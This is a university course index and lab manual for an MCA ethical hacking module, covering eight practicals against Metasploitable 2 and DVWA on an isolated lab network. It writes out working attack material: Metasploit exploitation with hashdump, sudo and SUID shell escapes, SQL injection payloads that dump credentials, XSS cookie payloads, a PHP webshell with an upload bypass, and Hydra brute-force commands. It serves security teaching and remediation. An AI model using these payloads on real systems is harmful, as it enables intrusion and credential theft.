# 🛡️ Ethical Hacking & Penetration Testing — Master Course Index, Practicals & Capstone Guide

> [!NOTE]
> **Course Metadata — L J Institute of Computer Applications (LJ University)**
> - **Program:** Master of Computer Applications (MCA) — Batch 2025, Semester III
> - **Category:** Discipline Specific Core – III (`Ethical Hacking & Penetration Testing`)
> - **Scheme & Credits:** Theory: `3` hrs/wk | Tutorial: `0` | Lab: `4` hrs/wk | Total Credits: `5`
> - **Lab Stack:** Kali Linux (Attacker) • Metasploitable 2 & DVWA (Targets) • Isolated Host-Only Network • Nessus Essentials

---

## 📑 Table of Contents

1. [📚 Study Material Navigation (Units I–V)](#-study-material-navigation-units-iv)
2. [🎯 Course Objectives (COs) & Program Outcomes (POs)](#-course-objectives-cos--program-outcomes-pos)
3. [🔗 CO–PO Mapping Matrix](#-copo-mapping-matrix)
4. [⚙️ Prerequisites & Isolated Virtual Lab Architecture](#️-prerequisites--isolated-virtual-lab-architecture)
5. [🧪 Complete Lab Manual: Practicals 1–8 (Walkthroughs & Observation Q&A)](#-complete-lab-manual-practicals-18-walkthroughs--observation-qa)
6. [🏆 Capstone Project: Full VAPT Report (Weeks 11–13)](#-capstone-project-full-vapt-report-weeks-1113)
7. [📖 Official Reference Books](#-official-reference-books)

---

## 📚 Study Material Navigation (Units I–V)

Each unit is authored as a standalone, exam-ready textbook chapter designed to match **25–35 formatted DOCX/PDF pages** in depth, covering every syllabus topic and its technical sub-parts without omitting any concept or introducing out-of-syllabus material.

| Unit | Study Guide File | Weightage | Hours | Core Focus |
| :---: | :--- | :---: | :---: | :--- |
| **Unit I** | [Unit 1: Fundamentals, Legal Frameworks & Methodologies](./Unit_1_Fundamentals_Legal_Frameworks_and_Methodologies.md) | `20%` | `6` | Hacker types, IT Act 2000, RoE/NDA/Scope, 5 Phases, Cyber Kill Chain, Red/Blue/Purple Teams, VAPT vs PT vs VA, PTES, OWASP TG v4.2, Lab Overview |
| **Unit II** | [Unit 2: Reconnaissance, Scanning, Enumeration & Vulnerability Assessment](./Unit_2_Reconnaissance_Scanning_Enumeration_and_Vulnerability_Assessment.md) | `20%` | `8` | Passive OSINT (Google Dorks, WHOIS, DNS, Shodan, theHarvester, Maltego, LinkedIn, Recon-NG), Nmap & NSE, Netcat, SMB/SNMP/SMTP/NetBIOS, Nessus, CVSS v3.1, CVE/NVD, False Positives |
| **Unit III** | [Unit 3: Exploitation, Privilege Escalation & Password Attacks](./Unit_3_Exploitation_Privilege_Escalation_and_Password_Attacks.md) | `20%` | `8` | Metasploit architecture & `msfconsole`, Staged vs Stageless, MSFvenom, `multi/handler`, Meterpreter, Linux & Windows PrivEsc, GTFOBins, John, Hashcat, Hydra |
| **Unit IV** | [Unit 4: Web Application Security, OWASP & DVWA Exploitation](./Unit_4_Web_Application_Security_OWASP_and_DVWA_Exploitation.md) | `25%` | `8` | OWASP Top 10 (A01–A08 SSRF), Burp Suite Community Edition, DVWA SQLi (Low/Medium), Reflected/Stored/DOM XSS, Cookie Theft, File Upload Webshell, CSRF, Brute Force |
| **Unit V** | [Unit 5: VAPT Reporting, CVSS Calculation, Ethics & Certifications](./Unit_5_VAPT_Reporting_CVSS_Ethics_and_Certifications.md) | `15%` | `6` | Pentest Report Structure, Executive Summary, Technical Findings, CVSS v3.1 Base Score Math & Examples, Risk Heat Map, Remediation Strategies, Responsible Disclosure, Certifications |

> [!TIP]
> **Exam Weightage Strategy:** Notice that **Unit IV carries the highest weightage (`25%`)**, followed by **Units I, II, and III (`20%` each)**, and **Unit V (`15%`)**. Never skip Unit V—it directly drives the **30-mark Capstone Report** and high-scoring CVSS calculation questions!

---

## 🎯 Course Objectives (COs) & Program Outcomes (POs)

### Course Objectives (COs)

| CO Code | Course Objective Description | Primary Unit(s) |
| :---: | :--- | :---: |
| **CO1** | Explain hacker types, legal frameworks (IT Act, Rules of Engagement), the 5 phases of ethical hacking, the Cyber Kill Chain, and Red/Blue/Purple Team roles. | Unit I |
| **CO2** | Apply passive OSINT and active scanning (Nmap, theHarvester, Shodan) and vulnerability scanning (Nessus) to gather intelligence on authorised targets. | Unit II |
| **CO3** | Execute exploitation and post-exploitation on a lab target using Metasploit and Meterpreter; perform Linux privilege escalation. | Unit III |
| **CO4** | Perform web application penetration testing on DVWA – manually exploit SQLi, Reflected XSS, Stored XSS, and file upload vulnerabilities using Burp Suite. | Unit IV |
| **CO5** | Write a complete VAPT report containing Executive Summary, technical findings with CVSS scores, evidence screenshots, and remediation recommendations. | Unit V |

### Program Outcomes (POs)

| PO Code | Program Outcome | What It Means in This Subject |
| :---: | :--- | :--- |
| **PO1** | Computational Knowledge | Applying TCP/IP, OS internals, HTTP, SQL, and cryptography fundamentals to security testing |
| **PO2** | Problem Analysis | Interpreting scan results, CVSS vectors, filter bypasses, and exploit preconditions |
| **PO3** | Design and Development of Solutions | Designing remediation controls, parameterized queries, CSP, and secure configurations |
| **PO4** | Modern Tool Usage | Operating Kali Linux, Nmap, Nessus, Metasploit, Burp Suite, John, Hashcat, and Hydra |
| **PO5** | Individual and Team Work | Collaborating across Red/Blue/Purple teams and scoping multi-tester assessments |
| **PO6** | Professional Ethics | Strictly enforcing written authorization, NDA compliance, data protection, and responsible disclosure |
| **PO7** | Communication Skills | Translating technical vulnerabilities into non-technical Executive Summaries and Risk Heat Maps |
| **PO8** | Life-long Learning | Pursuing industry certifications (Security+, CEH, eJPT, OSCP) and tracking new CVEs |

---

## 🔗 CO–PO Mapping Matrix

**Mapping Scale:** `3` = High | `2` = Moderate | `1` = Low

| COs \ POs | PO1 | PO2 | PO3 | PO4 | PO5 | PO6 | PO7 | PO8 |
| :---: | :---: | :---: | :---: | :---: | :---: | :---: | :---: | :---: |
| **CO1** | **3** | 2 | 2 | **3** | 1 | **3** | 1 | 2 |
| **CO2** | 2 | **3** | **3** | **3** | 2 | 2 | 1 | 2 |
| **CO3** | 2 | **3** | **3** | **3** | 2 | 2 | 1 | 2 |
| **CO4** | 2 | **3** | **3** | **3** | 2 | 2 | 2 | 2 |
| **CO5** | 2 | 2 | 2 | 2 | **3** | **3** | **3** | **3** |

---

## ⚙️ Prerequisites & Isolated Virtual Lab Architecture

Before starting any practical, the syllabus specifies three mandatory prerequisites:
1. **CSF & NS (Subject 1)** completed or concurrent — solid understanding of networking, ports, and protocols (TCP/UDP, HTTP, DNS, SMB, SSH).
2. **Basic Linux CLI Navigation** — navigating directories (`cd`, `ls`, `pwd`), permissions (`chmod`, `chown`), text inspection (`cat`, `grep`, `less`), and process/network inspection (`ps`, `ifconfig`/`ip a`).
3. **Lab Machines on an Isolated Host-Only Network:**
   - **Attacker VM:** Kali Linux (with **Nessus Essentials**, Nmap, Metasploit Framework, Burp Suite Community Edition, John the Ripper, Hashcat, Hydra, `theHarvester`, `enum4linux`).
   - **Target VM 1:** Metasploitable 2 (intentionally vulnerable Linux server hosting vulnerable services such as `vsftpd 2.3.4`, Samba, SSH, and **DVWA**).
   - **Target Web App:** DVWA (Damn Vulnerable Web Application) hosted on Metasploitable 2 or a dedicated Ubuntu/LAMP VM.

```mermaid
flowchart LR
    Host["🖥️ Host Machine (Windows/Linux)\nVirtualBox / VMware"]
    subgraph IsolatedNet["🔒 Isolated Host-Only Network (e.g., 192.168.56.0/24 - No Internet Route to Targets)"]
        Kali["🐉 Kali Linux (Attacker)\n192.168.56.101\nNmap | Nessus | Metasploit | Burp"]
        Meta2["🎯 Metasploitable 2 (Target)\n192.168.56.102\nvsftpd | SSH | SMB | DVWA"]
        Ubuntu["🐧 Faculty Ubuntu VM (Optional PrivEsc)\n192.168.56.103\nPlanted SUID / sudo misconfigs"]
    end
    Host --- IsolatedNet
    Kali -- "Authorized Attack Traffic Only" --> Meta2
    Kali -- "PrivEsc Lab" --> Ubuntu
```

> [!CAUTION]
> **Why Host-Only Networking Is Mandatory:** Metasploitable 2 and DVWA contain deliberate critical backdoors and default credentials (`msfadmin:msfadmin`, `admin:password`). Never place them on a Bridged network exposed to college Wi-Fi or the public internet—other devices could compromise your VM or pivot to your host system.

---

## 🧪 Complete Lab Manual: Practicals 1–8 (Walkthroughs & Observation Q&A)

### Practical 1 — Lab Setup & OSINT Reconnaissance
- **Estimated Time:** `3 hrs`
- **Objective:** Verify lab environment isolation, confirm all tools are functional, and perform passive OSINT reconnaissance on a simulated target.
- **Environment:** Kali Linux, Metasploitable 2
- **Tools:** `ifconfig`, `nmap`, Firefox, `theHarvester`, `dig`, `WHOIS`

#### Execution Checklist & Commands
```bash
# 1. Verify Host-Only IP address on Kali Linux
ifconfig
# Check connectivity to target Metasploitable 2
ping -c 3 192.168.56.102

# 2. Quick Nmap check to confirm DVWA / HTTP port 80 is reachable
nmap -p 80 -sV 192.168.56.102

# 3. Verify DVWA in Firefox: browse to http://192.168.56.102/dvwa

# 4. Passive OSINT (on an authorized/simulated public training domain)
whois example.com
dig example.com A
dig example.com MX
dig example.com NS
dig example.com TXT
# Attempt DNS Zone Transfer (AXFR) against an authoritative nameserver
dig axfr @ns1.example.com example.com

# 5. Harvest emails and subdomains passively
theHarvester -d example.com -b crtsh,bing,duckduckgo
```

#### Expected Outputs
- Both VM IPs documented (e.g., Kali `192.168.56.101`, Metasploitable 2 `192.168.56.102`).
- Screenshot of DVWA login page working in Firefox.
- `theHarvester` output showing discovered subdomains, hosts, and email addresses.
- DNS records table (`A`, `MX`, `NS`, `TXT`) and Zone Transfer (`AXFR`) result (`Transfer failed` / `REFUSED` on secure servers, or full zone dump if misconfigured).

#### Observation Questions & Model Answers
1. **Why does a successful DNS zone transfer (`AXFR`) represent a security risk?**
   > A DNS zone transfer is meant only for replicating zone files between primary and secondary authoritative DNS servers. If misconfigured to allow `AXFR` queries from any external IP, an attacker receives the **entire internal and external DNS map** of the organization in one request—revealing hidden subdomains (`dev.`, `staging.`, `vpn.`, `admin.`), internal IP schemes, mail servers, and server roles, drastically shrinking the reconnaissance phase.
2. **From the LinkedIn OSINT results, what information could an attacker use for a spear-phishing attack?**
   > Attackers harvest **employee full names, job titles/departments (e.g., Finance, HR, IT Helpdesk), reporting hierarchies, email naming conventions (`firstname.lastname@company.com`), office locations, and tech stack keywords** from profiles and job postings. Using this context, the attacker crafts a highly believable pretext email (e.g., impersonating a newly promoted manager or IT admin requesting urgent invoice approval or a password reset).

---

### Practical 2 — Active Scanning and Vulnerability Assessment
- **Estimated Time:** `4 hrs`
- **Objective:** Conduct comprehensive Nmap scanning against Metasploitable 2 and run a Nessus vulnerability scan; build a prioritised finding list.
- **Environment:** Kali Linux → Metasploitable 2
- **Tools:** `nmap`, Nessus Essentials

#### Execution Checklist & Commands
```bash
# Full TCP port scan with version detection, default scripts, and OS fingerprinting
sudo nmap -sS -sV -O -sC -p- -T4 192.168.56.102 -oA meta2_full_tcp

# NSE vulnerability script scan on discovered open ports
sudo nmap --script=vuln -p 21,22,23,25,80,139,445,3306 192.168.56.102

# Selective UDP scan on key ports (SNMP 161, DNS 53, TFTP 69)
sudo nmap -sU -p 53,69,161 192.168.56.102
```
- In **Nessus Essentials** (`https://localhost:8834`), create a **Basic Network Scan**, set Target to `192.168.56.102`, launch scan, and export/read findings grouped by **Critical / High / Medium / Low**.

#### Observation Questions & Model Answers
1. **Nessus gives you CVSS 9.8 for a finding. Does that automatically make it your top priority? What other factors matter?**
   > **No.** CVSS measures technical severity in isolation, not business risk in context. Other critical factors include:
   > - **Exploitability / Public Exploit Availability:** Is there an active weaponized exploit in the wild?
   > - **Asset Exposure & Network Reachability:** Is the service internet-facing or buried behind a firewall/VPN?
   > - **False Positive Verification:** Automated scanners frequently misread backported security patches on Linux distros as vulnerable versions.
   > - **Business Impact & Data Sensitivity:** A CVSS 7.5 flaw on a database holding customer PII or payment records often outranks a CVSS 9.8 flaw on an isolated test printer.
   > - **Compensating Controls:** Presence of WAFs, IPS, or strict IP allow-lists.
2. **What is the difference between a vulnerability scan and a penetration test?**
   > A **Vulnerability Scan** (e.g., Nessus) is an automated, broad sweep that identifies *potential* known weaknesses by matching banners, versions, and signatures against CVE databases—it stops at detection and may contain false positives. A **Penetration Test** is a human-led, goal-oriented simulated attack that manually validates vulnerabilities, **actively exploits them**, chains low/medium flaws together, performs post-exploitation/privilege escalation, measures real business impact, and eliminates false positives.

---

### Practical 3 — Exploitation with Metasploit Framework
- **Estimated Time:** `5 hrs`
- **Objective:** Gain a Meterpreter shell on Metasploitable 2 using a known exploit; execute post-exploitation commands.
- **Environment:** Kali Linux → Metasploitable 2
- **Tools:** `msfconsole`

#### Execution Checklist & Commands
```bash
msfconsole
# Example 1: vsftpd 2.3.4 Backdoor (gives direct root command shell)
msf6 > search vsftpd 2.3.4
msf6 > use exploit/unix/ftp/vsftpd_234_backdoor
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > set RHOSTS 192.168.56.102
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > run

# Example 2: Samba usermap_script or PHP-CGI / Java RMI / UnrealIRCd for Meterpreter or shell upgrade
# Or upgrade shell session to Meterpreter: sessions -u 1
meterpreter > sysinfo
meterpreter > getuid
meterpreter > ps
meterpreter > download /etc/passwd /root/meta2_passwd
meterpreter > hashdump
meterpreter > run post/multi/recon/local_exploit_suggester
```

#### Expected Outputs
- Screenshot of Meterpreter prompt showing target hostname (`sysinfo`).
- `/etc/passwd` downloaded locally on Kali.
- `hashdump` output (when running as root).
- `local_exploit_suggester` output listing candidate local privilege escalation modules.

#### Observation Questions & Model Answers
1. **The `vsftpd 2.3.4` backdoor was introduced maliciously into the source code. What does this tell us about supply chain security?**
   > In 2011, an attacker compromised the official `vsftpd` download archive and inserted a backdoor triggered by a `:)` smiley face in the FTP username, opening a root shell on TCP port `6200`. This demonstrates that **trusted upstream source code, third-party libraries, and package mirrors can be poisoned before deployment**. Organizations cannot rely only on perimeter firewalls—they must verify **cryptographic checksums/PGP signatures**, maintain a **Software Bill of Materials (SBOM)**, and monitor outbound/unexpected listening ports.
2. **Your Meterpreter shell runs as the `daemon` user. Why is it important to escalate to `root` before post-exploitation?**
   > As a low-privilege service account like `daemon`, the attacker is restricted by Linux DAC permissions: they **cannot read `/etc/shadow`** (password hashes), cannot access other users' home directories or sensitive database configs, cannot install persistent system-level services, and cannot clear system logs (`/var/log/auth.log`). Escalating to `root` (`UID 0`) removes all OS-enforced barriers, enabling full credential harvesting (`hashdump`), lateral movement, and complete system control.

---

### Practical 4 — Linux Privilege Escalation
- **Estimated Time:** `4 hrs`
- **Objective:** Escalate from a low-privilege shell to root using SUID binary and `sudo` misconfiguration techniques.
- **Environment:** Kali Linux → Metasploitable 2 or faculty-provided Ubuntu VM with planted misconfigurations
- **Tools:** `msfconsole` (initial access), `find`, `sudo`, `bash`, GTFOBins

#### Execution Checklist & Commands
```bash
# 1. Enumerate sudo privileges
sudo -l

# Example sudo misconfiguration: (ALL) NOPASSWD: /usr/bin/vim
sudo vim -c ':!/bin/bash'

# 2. Enumerate all SUID binaries on the system
find / -perm -4000 -type f 2>/dev/null

# Example SUID exploit via GTFOBins (e.g., if /usr/bin/find has SUID bit set)
/usr/bin/find . -exec /bin/sh -p \; -quit

# 3. Verify root escalation & post-exploitation checks
id
head -n 3 /etc/shadow
```

#### Observation Questions & Model Answers
1. **Why is giving a regular user `sudo` privileges to a text editor like `vim` a critical security mistake?**
   > Many standard Unix utilities—including `vim`, `nano`, `less`, `man`, `find`, and `awk`—have built-in shell escape or command-execution features. When `vim` runs with `sudo`, executing `:!/bin/bash` (or `vim -c ':!/bin/sh'`) spawns an interactive shell **inheriting `vim`'s elevated `root` EUID/UID**. Thus, granting `sudo` to an editor is functionally identical to granting `sudo ALL`.
2. **What is the `/etc/shadow` file and why does reading it represent a significant post-exploitation win for an attacker?**
   > `/etc/shadow` stores the **salted cryptographic password hashes** (plus password aging policies) for all local Linux accounts and is readable only by `root` (permissions `0640` or `0000`, owned by `root:shadow`). Reading `/etc/shadow` allows an attacker to transfer the hashes offline to Kali and crack them with **John the Ripper** or **Hashcat** (using `rockyou.txt`), uncovering plaintext passwords that are often reused across SSH, databases, Windows AD, or admin portals.

---

### Practical 5 — Web App Testing: SQL Injection on DVWA
- **Estimated Time:** `5 hrs`
- **Objective:** Manually exploit SQL Injection at Low and Medium security levels on DVWA using Burp Suite; extract database contents.
- **Environment:** Kali Linux; DVWA at `http://192.168.x.target/dvwa`
- **Tools:** Burp Suite Community Edition, Firefox (configured via FoxyProxy)

#### Execution Checklist & Payloads
```sql
-- 1. Confirm SQLi via Error-Based test (Low Security)
1'

-- 2. Column Enumeration with ORDER BY
1' ORDER BY 1#
1' ORDER BY 2#
1' ORDER BY 3#   -- Fails -> 2 columns exist

-- 3. Identify printable columns with UNION SELECT
1' UNION SELECT null, null#
1' UNION SELECT 1, 2#

-- 4. Extract DB version and current database name
1' UNION SELECT version(), database()#

-- 5. Enumerate tables in current database
1' UNION SELECT table_name, null FROM information_schema.tables WHERE table_schema=database()#

-- 6. Enumerate columns in 'users' table
1' UNION SELECT column_name, null FROM information_schema.columns WHERE table_name='users'#

-- 7. Dump usernames and MD5 password hashes
1' UNION SELECT user, password FROM users#
```
- **Medium Security Bypass:** DVWA Medium uses a `<select>` dropdown via `POST` (`id=1&Submit=Submit`) and calls `mysqli_real_escape_string()`. Send the `POST` request to **Burp Repeater** and inject **without quotes** (numeric injection):
  `id=1 UNION SELECT user, password FROM users&Submit=Submit`

#### Observation Questions & Model Answers
1. **The passwords you extracted are MD5 hashes. Why is MD5 insufficient for password storage? What should be used instead?**
   > MD5 is a **fast, unsalted general-purpose cryptographic hash** designed for speed, not password security. Modern GPUs compute billions of MD5 hashes per second, enabling rapid brute-forcing and precomputed **rainbow table** lookups, and identical passwords produce identical hashes. Instead, applications must use **slow, memory-hard, automatically salted password-hashing algorithms** such as **Argon2id** (OWASP primary recommendation), **bcrypt**, or **scrypt**.
2. **How would a parameterised query prevent SQL injection?**
   > A parameterised query (Prepared Statement, e.g., PDO/MySQLi `prepare()` + `bind_param()`) **separates SQL code structure from user-supplied data**. The database engine compiles the SQL query plan first with placeholders (`?`), and then binds the user input strictly as a literal data value—never interpreting quotes, `UNION`, or `--`/`#` inside the input as executable SQL syntax.

---

### Practical 6 — Web App Testing: XSS and File Upload on DVWA
- **Estimated Time:** `4 hrs`
- **Objective:** Demonstrate Reflected XSS, Stored XSS, and file upload vulnerabilities on DVWA at Low and Medium security levels.
- **Environment:** Kali Linux; DVWA; Burp Suite Community
- **Tools:** Burp Suite, Firefox DevTools

#### Execution Checklist & Payloads
```html
<!-- Reflected XSS (Low) -->
<script>alert('XSS-Low')</script>

<!-- Reflected XSS (Medium - bypasses str_replace('<script>', '', $name)) -->
<sCrIpT>alert('XSS-Medium')</sCrIpT>
<!-- Or nested tag bypass -->
<scr<script>ipt>alert(1)</script>

<!-- Stored XSS (Low - Guestbook) -->
<script>alert(document.cookie)</script>
```
```php
<?php
// Simple PHP Webshell (shell.php) for File Upload Lab
if(isset($_GET['cmd'])) {
    system($_GET['cmd']);
}
?>
```
- **Medium Security File Upload Bypass:** Rename `shell.php` or intercept the multipart `POST` upload in **Burp Proxy** and modify `Content-Type: application/x-php` to `Content-Type: image/jpeg` (bypassing client/MIME-type validation). Access uploaded shell at `/dvwa/hackable/uploads/shell.php?cmd=id`.

#### Observation Questions & Model Answers
1. **What is Content Security Policy (CSP) and how does it defend against XSS?**
   > **Content Security Policy (CSP)** is an HTTP response security header (`Content-Security-Policy`) that tells the browser **which script sources are trusted and allowed to execute**. A strong CSP (e.g., `default-src 'self'; script-src 'self' 'nonce-...'`) **blocks inline `<script>` tags**, blocks `javascript:` URLs, restricts `eval()`, and stops scripts loaded from unauthorized external domains—preventing injected XSS payloads from executing even if HTML escaping failed.
2. **The file upload vulnerability allowed a PHP webshell. List 3 server-side controls that would have prevented this.**
   > 1. **Strict Extension Allow-Listing:** Accept only explicitly safe extensions (`.jpg`, `.png`) rather than blacklisting `.php`, and inspect the actual file **magic bytes** (file signature) rather than trusting the spoofable `Content-Type` header.
   > 2. **Store Uploads Outside the Web Root & Rename Files:** Save uploaded files outside `/var/www/html` (or in object storage like S3) with randomized UUID filenames, serving them via a download handler with `Content-Disposition: attachment`.
   > 3. **Disable Script Execution in the Upload Directory:** Configure Apache/Nginx to disable PHP/script execution inside the upload folder (e.g., `php_flag engine off` or `RemoveHandler .php`).

---

### Practical 7 — Password Cracking and Hydra Brute Force
- **Estimated Time:** `4 hrs`
- **Objective:** Crack password hashes using John the Ripper and Hashcat; perform online brute force against DVWA login with Hydra.
- **Environment:** Kali Linux; Metasploitable 2; DVWA
- **Tools:** `john`, `hashcat`, `hydra`, `/usr/share/wordlists/rockyou.txt`

#### Execution Checklist & Commands
```bash
# Extract rockyou.txt if gzipped
sudo gzip -d /usr/share/wordlists/rockyou.txt.gz

# 1. John the Ripper dictionary attack (e.g., raw-md5 or Linux shadow)
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --show --format=raw-md5 hashes.txt

# 2. Hashcat cracking by mode (Mode 0 = MD5, Mode 1800 = sha512crypt)
hashcat -m 0 -a 0 hashes.txt /usr/share/wordlists/rockyou.txt
hashcat -m 0 hashes.txt --show

# 3. Hydra online brute force against SSH
hydra -l msfadmin -P /usr/share/wordlists/rockyou.txt ssh://192.168.56.102 -t 4

# 4. Hydra online brute force against HTTP POST Login Form (DVWA)
hydra -l admin -P /usr/share/wordlists/rockyou.txt 192.168.56.102 http-post-form \
  "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed"
```

#### Observation Questions & Model Answers
1. **Why does adding a salt to a password hash dramatically increase cracking time even with the same dictionary?**
   > A **salt** is a unique, random string concatenated with each user's password *before* hashing (`Hash(salt + password)`). Because every user has a different salt:
   > - **Precomputed Rainbow Tables become useless** (the attacker would need a separate table for every unique salt).
   > - **Identical passwords produce completely different hashes**, so cracking cannot be batched across users—the attacker must hash every word in `rockyou.txt` individually for **each target account**, multiplying total computation by the number of users.
2. **From a defender's perspective, what detection rule in Splunk would alert on an SSH brute force attack?**
   > Monitor `/var/log/auth.log` (or `sshd` syslog events) for bursts of **`Failed password` / `Invalid user`** events from the same source IP (`src_ip`) within a short window:
   > ```spl
   > index=linux sourcetype=linux_secure "Failed password"
   > | bin _time span=5m
   > | stats count by _time, src_ip, user
   > | where count >= 10
   > ```
   > Trigger a high-severity alert (or automated Fail2Ban / firewall block) when a single `src_ip` generates 10+ failed SSH authentications within 5 minutes.

---

### Practical 8 — Putting It Together: Mini VAPT Assessment
- **Estimated Time:** `5 hrs`
- **Objective:** Conduct a mini end-to-end penetration test against Metasploitable 2 following the 5-phase methodology and document findings in a structured format ready for the capstone report.
- **Environment:** Kali Linux → Metasploitable 2 + DVWA
- **Tools:** All tools used in Practicals 1–7

#### Observation Questions & Model Answers
1. **You found 12 vulnerabilities. The client says they can fix only 3 this month. How do you decide which 3 to recommend?**
   > Prioritize by **True Risk = Likelihood of Exploitation × Business Impact**, rather than CVSS alone:
   > 1. **Actively Exploitable Critical/High Flaws on Exposed Entry Points:** e.g., unauthenticated RCE (`vsftpd` backdoor / PHP-CGI) or SQL Injection dumping the user credentials table.
   > 2. **Attack-Chain Enablers (Choke Points):** Fixing an initial access bug or a weak `sudo` privilege escalation breaks the entire kill chain.
   > 3. **High-Impact / Low-Effort Quick Wins:** e.g., disabling default credentials or patching a single vulnerable service that protects crown-jewel data.
2. **What is the difference between a grey-box and a black-box penetration test, and when would you choose each?**
   > - **Black-Box Test:** The tester receives **zero internal knowledge** (often only a company name or IP/URL), simulating a real external attacker. Choose it to test **external perimeter defense and SOC detection/response**.
   > - **Grey-Box Test:** The tester receives **partial internal knowledge** (architecture overview, valid low-privilege user credentials, API docs, or scoped URLs). Choose it for **efficient, deep coverage** within a fixed timeframe (e.g., finding IDORs, privilege escalation, and business-logic flaws behind authentication).

---

## 🏆 Capstone Project: Full VAPT Report (Weeks 11–13)

- **Estimated Time:** `12 hrs`
- **Objective:** Expand Practical 8 into a complete, professionally structured penetration test report for a simulated client engagement.
- **Required Deliverable Sections:**
  1. **Cover Page** (Tester, Date, Target, Scope, Classification)
  2. **Executive Summary** (1 page, non-technical — what was found, overall risk, top 3 recommendations)
  3. **Scope & Methodology** (Tools used, testing approach, timeframe)
  4. **Technical Findings** (**Minimum 6 findings**, each containing: Title, Severity [CVSS v3.1 score + qualitative rating], Affected System/Component, Vulnerability Description, Proof of Concept / Evidence Screenshot, Business Impact, Remediation Recommendation, Reference [CVE/CWE])
  5. **Risk Heat Map** (Plotting findings by Likelihood vs. Impact)
  6. **Remediation Priority Table** (Ordered action plan with timelines/owners)
  7. **Conclusion**

### Assessment Rubric (`30 Marks`)

| Criterion | Marks | What Evaluators Check |
| :--- | :---: | :--- |
| **Finding Quality & Evidence** | `15` | Valid, reproducible vulnerabilities; clean PoC commands & annotated screenshots; accurate Business Impact & Remediation |
| **Report Structure & Writing** | `10` | Complete required sections; truly non-technical 1-page Executive Summary; clear formatting, Risk Heat Map, Priority Table |
| **CVSS Accuracy** | `5` | Correct CVSS v3.1 vector strings, base scores, and matching Critical/High/Medium/Low qualitative ratings |

> [!TIP]
> Refer to [**Unit 5**](./Unit_5_VAPT_Reporting_CVSS_Ethics_and_Certifications.md) for full step-by-step CVSS v3.1 calculation examples, a complete Technical Finding template, and a Risk Heat Map grid you can reuse directly for your Capstone!

---

## 📖 Official Reference Books

1. **Georgia Weidman** — *Penetration Testing: A Hands-On Introduction to Hacking*, No Starch Press
2. **David Kennedy et al.** — *Metasploit: The Penetration Tester's Guide*, No Starch Press
3. **Dafydd Stuttard & Marcus Pinto** — *The Web Application Hacker's Handbook*, Wiley
4. **Jon Erickson** — *Hacking: The Art of Exploitation*, No Starch Press
5. **OWASP Foundation** — *OWASP Testing Guide v4.2* (`https://owasp.org`)
